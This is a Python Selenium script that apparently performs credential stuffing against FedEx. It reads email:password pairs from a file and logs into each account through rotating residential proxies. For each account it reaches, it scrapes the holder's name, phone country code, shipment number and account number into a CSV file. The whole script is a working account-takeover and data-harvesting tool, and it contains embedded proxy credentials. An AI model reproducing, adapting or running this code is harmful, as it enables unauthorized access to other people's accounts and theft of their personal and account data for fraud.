from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.options import Options
# from selenium.webdriver.chrome.service import Service as ChromeService
# from webdriver_manager.chrome import ChromeDriverManager
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
import time
import csv
import random

proxies_list = [
    "res.proxy-seller.com:10000",
    "res.proxy-seller.com:10001",
    "res.proxy-seller.com:10002",
    "res.proxy-seller.com:10003",
    "res.proxy-seller.com:10004",
    "res.proxy-seller.com:10005",
    "res.proxy-seller.com:10006",
    "res.proxy-seller.com:10007",
    "res.proxy-seller.com:10008",
    "res.proxy-seller.com:10009",
]
    
proxy = random.choice(proxies_list)
# proxy = f"http://bbadb9223e47ede1:RNW78Fm5@{proxy}"
chrome_options = Options()
chrome_options.add_argument("--incognito")
chrome_options.add_argument(f'--proxy-server={proxy}')
chrome_options.add_argument('--proxy-auth=bc26ebcf04275f58:RNW78Fm5')
chrome_options.add_extension("proxy.zip")

driver = webdriver.Chrome(options=chrome_options)
driver.maximize_window()

#wait for 3 seconds
wait = WebDriverWait(driver, 5)

#csv file path
csv_file_path = 'fedex_data.csv'

#create csv file
with open(csv_file_path, mode='w', newline='') as file:
    writer = csv.writer(file)
    # Write header row
    writer.writerow(["First Name", "Last Name", "Country Code", "Shipment Number", "Account Number"])

def logout():
    try:
        user_menu = wait.until(EC.element_to_be_clickable((
            By.CSS_SELECTOR, 
            "button.fdx-sjson-menu-login"
        )))
        user_menu.click()
    except:
      print("Could not find user menu button")

    # Then attempt logout
    try:
        logout_button = wait.until(EC.element_to_be_clickable((By.XPATH, "//a[@title='LOG OUT']")))  
        logout_button.click()
    except:
      print("Could not find logout button")

def find_close_button():
    try:
        close_button = wait.until(EC.element_to_be_clickable((
            By.CSS_SELECTOR, 
            "button.fdx-c-dialog__header__btn-close.fdx-c-button.fdx-c-button--icon.ng-star-inserted"
        )))
        return close_button
    except:
        print("Could not find close button")
        return None

#scrape the site
def scrape_website(line):
    email, password = line.split(':') #split email and password
    print(email, password)

    # Open the FedEx login page
    driver.get("https://www.fedex.com/secure-login/#/credentials")

    # Find the email and password fields and enter the credentials
    try:
      email_field = wait.until(EC.visibility_of_element_located((By.ID, "username")))
      password_field = wait.until(EC.visibility_of_element_located((By.ID, "password")))
      email_field.clear()
      password_field.clear()
      email_field.send_keys(email)
      password_field.send_keys(password)
    except:
      print("error occured while login")
      
    # Submit the login form
    try:    
      login_button = wait.until(EC.visibility_of_element_located((By.XPATH, "//button[@type='submit']")))
      login_button.click()
      time.sleep(1)
    except:
      print("didn't click login button")

    close_button = find_close_button()
    if close_button:
      close_button.click()

    if "profile" in driver.current_url or "location" in driver.current_url or "logged-in" in driver.current_url:
      print("logined successfully")
      
      time.sleep(4)
        # Navigate to contact view page
      driver.get("https://www.fedex.com/profile/en-us/#/contact/edit")

      try: 
        firstName = wait.until(EC.visibility_of_element_located((By.ID, "firstName")))  # Update ID as needed
        first_name_text = firstName.get_attribute("value") if firstName.get_attribute("value") else ""
      except:
        first_name_text = ""
      print("First Name:", first_name_text)

      try:
        lastName = wait.until(EC.visibility_of_element_located((By.ID, "lastName")))    # Update ID as needed
        last_name_text = lastName.get_attribute("value") if lastName.get_attribute("value") else ""
      except:    
        last_name_text = ""
      print("Last Name:", last_name_text)

      try:
        country_code_select = wait.until(EC.visibility_of_element_located((By.ID, "provided-id-phone1_code")))
        selected_option = country_code_select.find_element(By.CSS_SELECTOR, "option:checked")
        country_code_text = selected_option.get_attribute("value") if selected_option.get_attribute("value") else ""
      except:
        country_code_text = ""
      print("Country Code:", country_code_text)
        
      time.sleep(1)

      driver.get("https://www.fedex.com/shippingplus/en-us/shipments-overview/all-shipments")

      try:
        shipment = wait.until(EC.visibility_of_element_located((
          By.XPATH, 
          "//span[contains(@class, 'fdx-u-fontweight--bold') and contains(@class, 'fdx-u-text-truncate') and contains(@class, 'ng-star-inserted')]"
        )))
        ship_number_text = shipment.text.split(" ")[0] if shipment.text else ""
      except:
        ship_number_text = ""
      print("Shipment Number:", ship_number_text)

      time.sleep(1)

      driver.get("https://www.fedex.com/apps/myprofile/accountmanagement/?locale=en_US&cntry_code=us&wpro=true")

      try:
        account_number = wait.until(EC.visibility_of_element_located((
          By.XPATH, 
          "//table[@id='tableContents']//td[2]"
        )))
        account_number_text = account_number.text if account_number.text else ""
      except:
        account_number_text = ""
      print("Account Number:", account_number_text)

      # Save data to CSV file
      with open(csv_file_path, mode='a', newline='') as file:
        writer = csv.writer(file)
        # Check if the data is valid
        if first_name_text == "" and last_name_text == "" and country_code_text == "" and ship_number_text == "" and account_number_text == "":
            # If data is not valid, skip to the next iteration
            # continue
            return None
        else:
            # If data is valid, write it to the CSV file
            writer.writerow([first_name_text, last_name_text, country_code_text, ship_number_text, account_number_text])
            print("saved")
            logout()
            return driver

    else:
      print("Login failed")
      return None
    
def main():
    with open('fedex.txt', 'r') as file:
        for line in file:     # continue to read the next line
            driver = scrape_website(line)
            if driver:
                try:
                    # Add your processing logic here
                    time.sleep(1)
                finally:
                    driver.quit()

if __name__ == "__main__":
    main()